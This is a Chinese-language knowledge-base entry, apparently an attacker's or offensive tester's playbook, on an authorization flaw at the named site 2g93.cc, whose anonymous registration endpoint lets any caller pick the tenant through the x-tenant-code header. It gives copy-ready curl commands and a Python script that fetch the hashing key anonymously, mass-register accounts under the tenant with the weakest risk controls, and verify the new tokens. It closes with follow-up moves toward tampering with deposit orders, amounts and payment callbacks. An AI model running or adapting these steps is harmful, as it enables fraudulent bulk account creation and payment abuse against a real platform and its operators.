# 2g93.cc 匿名注册接口按客户端 x-tenant-code 头决定建号租户（多租户身份归属可被任意匿名者指定）

> 归类：auth-validate control（多租户身份归属 / 授权边界校验缺失）。
> 同接口的**另一独立缺陷面**（验证码闸门未启用）见 kb#657；租户**配置面**越权读见 kb#1117。
> 本条只讲「建号落在哪个租户由客户端头决定」，与上述两条不重叠。

## 一、原理

会员侧 `/clientapi/LIVE-MEMBER/noauth/*` 属匿名白名单。注册接口

```
POST /clientapi/LIVE-MEMBER/noauth/register
```

在处理"往哪个租户建号"时，**直接采信客户端可控的请求头 `x-tenant-code`**，不校验请求来源、邀请关系、渠道、域名与该租户是否匹配。于是：

- 换 `x-tenant-code: 9BYL` → 账号建在 9BYL 租户下，回显 `tenantCode: "9BYL"`；
- 换 `x-tenant-code: 008U` → 账号建在 008U 租户下，回显 `tenantCode: "008U"`；
- 服务端还为该租户真实开户、建立独立账本（`getAccount` 的 `accountId == memberId`、`tenantCode` 一致、余额/累计充值/累计奖励全 `0.000`）。

意味着：**任意匿名者可自选租户归属来注册真实会员身份**。而各租户的注册风控是**独立配置**的（`getBaseConfig` 实测：默认租户 `ipRegistNum=50`、9BYL `ipRegistNum=200/ipLoginNum=1000/bankBindNum=5`、008U `ipRegistNum=999/bankBindNum=0`），所以"客户端选租户"等于"自选一套注册风控策略"（挑最松的那个）。

与 kb#657 的区别：
- kb#657 = 注册接口**不需要验证码**（任何租户下都能免验证码建号）；
- 本条 = **建号归属哪个租户由头决定**（可绕过该租户特有的 ipRegistNum/bankBindNum/邀请码等配置差异）。

## 二、前置条件

- 目标 HTTPS 443 公网可达，**无需任何账号 / Cookie / token / 签名**
- 已知 `md5Key`：匿名可取
  - `GET /api/pub/all?paths=env.md5Key`
  - 或 `GET /clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig`（见 kb#642 / kb#657）
- 全套 H5 业务头（**缺 `app-info` 会落 302，这是最常见的假阴性**）：
  - `x-tenant-code`（目标租户码）
  - `x-timestamp`（**毫秒**，13 位）
  - `x-device-id`（`H5|<32hex>`）
  - `x-app-version: 2.5.1`
  - `x-channel: H5`
  - `app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}`
  - `lang: zh_CN`
- 至少两个候选租户码：
  - 本租户（权威）：首页 SvelteKit `window._d("<base64>")` 内联配置里的 `env.tenant`
  - 他租户：全部前端 chunk 里 grep `tenantCode:"XXXX"` / `tenant==="XXXX"`（方法见 kb#1117 第七节）

## 三、复现（照抄）

### 0. 取 md5Key（匿名）

```bash
T=https://<TARGET>
curl -sk --noproxy '*' "$T/api/pub/all?paths=env.md5Key"
# → {"data":"<md5Key>"}，记为 MD5KEY
```

### 1. 租户存在性基线 + 阴性对照（先跑这发，证明头就是租户选择键）

```bash
TS=$(date +%s%3N); DEV="H5|$(openssl rand -hex 16)"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

probe() {   # $1 = tenantCode
  curl -sk --noproxy '*' -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
    "$T/clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig" \
    -H 'accept: application/json, text/plain, */*' \
    -H "x-tenant-code: $1" \
    -H "x-timestamp: $TS" \
    -H "x-device-id: $DEV" \
    -H 'x-app-version: 2.5.1' \
    -H 'x-channel: H5' \
    -H 'app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}' \
    -H 'lang: zh_CN'
}

probe 9BYL      # 200 + 100 字段对象
probe 008U      # 200 + 另一套 100 字段对象
probe ZZZ999    # 阴性对照：200 / 99B / {"success":true,"code":"200","data":null}
```

实测样本（`response-encrypt: false`，明文）：

| x-tenant-code | HTTP | len | data 关键字段 |
|---|---|---|---|
| 9BYL | 200 | 2847 | id=3、tenantCode="9BYL"、ipRegistNum=200、ipLoginNum=1000、bankBindNum=5、withdrawMaxAmount=50000000 |
| 008U | 200 | 2852 | id=84、tenantCode="008U"、ipRegistNum=999、ipLoginNum=999、betAmount=2、bankBindNum=0 |
| ZZZ999（不存在） | 200 | 99 | data:null |

判读：真实租户返回完整对象、不存在租户返回 `data:null` ⇒ 服务端是"按头查库命中记录"，不是统一兜底。

### 2. 注册到指定租户（核心）

```python
import requests, hashlib, json, time, os
requests.packages.urllib3.disable_warnings()

T        = "https://<TARGET>"
TENANT   = "9BYL"                        # ← 想建在哪个租户就写哪个
MD5KEY   = "<md5Key>"                    # 匿名取得
DEV      = "H5|" + os.urandom(16).hex()  # 32 hex；固定一个便于复用会话
PLAINPWD = "Abc123456"

H = {
    "x-tenant-code": TENANT,
    "x-timestamp": str(int(time.time() * 1000)),
    "x-device-id": DEV,
    "x-app-version": "2.5.1",
    "x-channel": "H5",
    "app-info": json.dumps({"os": "Android", "channel": "ZH9B", "clientVersion": "1.0.0"}),
    "lang": "zh_CN",
    "accept": "application/json, text/plain, */*",
}

# 1) 先确认该租户码有效（data 非 null）
r = requests.get(f"{T}/clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig",
                 headers=H, verify=False, timeout=20)
print(r.status_code, len(r.content), r.text[:160])

# 2) 注册：头里写谁，号就建在谁名下
h2 = dict(H); h2["Content-Type"] = "application/json;charset=UTF-8"
body = {
    "memberName": "wx" + os.urandom(5).hex(),
    "password": hashlib.md5((MD5KEY + PLAINPWD).encode()).hexdigest(),
}
r = requests.post(f"{T}/clientapi/LIVE-MEMBER/noauth/register",
                  headers=h2, json=body, verify=False, timeout=20)
print(r.status_code, r.text)          # 关注 data.tenantCode 是否 == TENANT
reg = r.json()["data"]
token, pub, priv = reg["token"], reg["webPublicKey"], reg["webPrivateKey"]

# 3) 身份真实生效（用各自租户头 + x-auth-token）
h3 = dict(H); h3["x-auth-token"] = token
for p in ("/clientapi/LIVE-ACCOUNT/getAccountBalance",
          "/clientapi/LIVE-ACCOUNT/getAccount"):
    r = requests.get(T + p, headers=h3, verify=False, timeout=20)
    print(p, r.status_code, "enc=", r.headers.get("response-encrypt"), "len=", len(r.content))
```

原始 HTTP 形态（等价的 curl）：

```http
POST /clientapi/LIVE-MEMBER/noauth/register HTTP/1.1
Host: <TARGET>
Content-Type: application/json;charset=UTF-8
x-tenant-code: 9BYL
x-timestamp: <ms>
x-device-id: H5|<32hex>
x-app-version: 2.5.1
x-channel: H5
app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}
lang: zh_CN

{"memberName":"<random8>","password":"<md5(md5Key+明文口令)>"}
```

实测回显（脱敏，HTTP 200 / response-encrypt:false / 1058B）：

```json
{"success":true,"code":"200","msg":"success","retry":false,"history":false,
 "data":{"memberId":"<MEMBER_ID>","tenantCode":"9BYL","memberAccno":"70798135",
         "memberName":"<random8>","nickname":"70798135",
         "token":"<REDACTED:member_token>","expiredTime":<ms+24h>,"loginTime":<ms>,
         "memberType":2,"webPublicKey":"0431f6c6…","webPrivateKey":"<REDACTED>",
         "deviceId":"H5|<32hex>","isSecurityQuestion":0,"phone":null,"configKey":"<...>"}}
```

关键：`data.tenantCode` 回显的是**请求头里那个值**（9BYL），而不是站点默认租户（2GAMXPJ）。

### 3. 身份真实生效（正/负对照，必做）

```http
GET /clientapi/LIVE-ACCOUNT/getAccountBalance HTTP/1.1
Host: <TARGET>
x-tenant-code: 9BYL
x-timestamp: <ms>
x-device-id: H5|<32hex>
x-app-version: 2.5.1
x-channel: H5
app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}
x-auth-token: <上一步的 token>
```

实测：

| 请求 | 结果 |
|---|---|
| `getAccountBalance`（正确租户头 + token） | 200、`response-encrypt: true`、SM2 解密后 `{"success":true,"code":"200","data":"0.000"}` |
| `getAccount`（正确租户头 + token） | 200、enc:true、`data.accountId == memberId`、`tenantCode=="9BYL"`、`balance/sumRecharge/sumReward/sumActivity` 全 `"0.000"`、`createTime` ≈ 注册时刻 |

⇒ 服务端为该租户**真实开户并建独立账本**，不是回显伪造。

### 4. 换第二个租户码重复 ⇒ 证明非单租户特例

仅把 `x-tenant-code` 改为 `008U`、`memberName`/`x-device-id` 换新值，重跑第 2–3 步：

```
POST /noauth/register → 200 {"data":{"memberId":"<另一 MEMBER_ID>","tenantCode":"008U","token":"<另一 token>"}}
GET  /LIVE-ACCOUNT/getAccountBalance → 200 enc:true data="0.000"
GET  /LIVE-ACCOUNT/getAccount        → 200 enc:true tenantCode="008U"
```

## 四、判据（缺一不可）

1. **归属跟随头**：`register` 响应的 `data.tenantCode` 等于请求头值（换头即换租户），不是站点默认租户。
2. **服务端真开户**：`getAccount` 的 `data.accountId == memberId`、`tenantCode` 与头一致、余额/累计字段全 `0.000`、`createTime` 与注册时刻吻合。
3. **身份可用**：`getAccountBalance` / `getAccount` 带 token 返回 `200` 且 `response-encrypt: true`（已进入业务层）；不带 token 的对照应回 `{"code":"403","msg":"109"}`。
4. **租户码有效性对照**：不存在的租户（如 `ZZZ999`）→ `getBaseConfig` 回 `data:null`（99B），真实租户回完整 100 字段对象 ⇒ 排除"统一兜底"。
5. **可重复性**：第二个、第三个租户码同样建号成功。
6. **证伪条件**：若换头注册回显 `tenantCode` 恒为默认租户（2GAMXPJ），或新 token 打 `LIVE-ACCOUNT/*` 回 401 ⇒ 本条不成立。实测分别回 9BYL / 008U 且 200 enc:true。

## 五、影响边界（如实声明，勿夸大）

- 已证：**可在任一有效租户下自建全新零余额身份**，并读写**本人**账户（余额/账变/资料）。
- 未证：**不能**读取该租户下其他会员的数据；也**不能**拿 A 租户 token + B 租户头跨租户读账户（kb#1117 实测 `{"code":"401","msg":"未登录，请登录后重试~"}`）。本条不是"跨租户读数据"，而是"新建身份的租户归属可控"。
- 风险定性：攻击者可挑选风控最松的租户（实测 008U `ipRegistNum=999`、`bankBindNum=0`）批量建号，绕过各租户自有注册风控/邀请码/设备绑定策略；也为后续资金类验证（充值下单、回调、订单状态机）提供无成本、可分租户的真实身份池。medium。

## 六、失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 302 跳转 | 缺 `app-info` 头（网关路由/端识别条件，最容易漏）；或漏 `x-channel` / `x-app-version` |
| `getBaseConfig` 回 `data:null` | 租户码不存在或大小写不符（本族为全大写字母+数字，如 `9BYL` / `008U` / `2GAMXPJ`）；先用首页 `env.tenant` 的自有租户码验证通道健在 |
| 注册回通用业务错误 | `password` 不是 `md5(md5Key + 明文)`（不是 md5(明文)、也不是 md5(明文+key)）；或 md5Key 取错版本 |
| 注册成功但 `tenantCode` 恒为默认值 | 该实例的租户键不是 `x-tenant-code`（可能改从 `domain`/`Origin`/query 取），或网关做了租户-域名绑定；换 `Origin`/`Referer`/子域名维度再试 |
| 新 token 打 `LIVE-ACCOUNT` 回 401 | token 放错位置（应为头 `x-auth-token`，不是 `Authorization: Bearer`），或租户头与建号时不一致 |
| 回 `403` / `msg:"109"` | 漏 `x-tenant-code` 或 `x-timestamp` |
| 响应乱码/密文 | `response-encrypt: true` 的接口需按站点 SM2 口径解密（用注册返回的 `webPrivateKey`）；注册接口本身是明文（false） |
| 注册被限速 | `ipRegistNum` 是该租户的注册限速（本目标 50/200/999 三档），换租户头或降速；不是验证码生效 |

## 七、影响与后续打法

- 直接消除资金类验证「需真实登录态」的前置门槛，且可按租户挑选风控最松的入口批量建号。
- 后续可接：充值下单 `rateType`/amount 篡改（kb#752）、支付回调验签材料比对、订单号/金额篡改、订单状态机与账变接口读写面探测（用本条产出的自有账号，最小样本、只读优先）。
- 若目标是伪造入金闭环，本条只提供"身份"，不构成入金；入金路径仍需在支付面单独取证。

## 八、留档（原始执行）

任务 #171：`i53706/reg_probe.py`、`i53706/tenant_acct.py`；逐条原始响应 `shared/tenant_register.jsonl`、`i53706/acc_9BYL.json`、`i53706/acc_008U.json`（本条目已脱敏 md5Key / token / webPrivateKey / memberId）。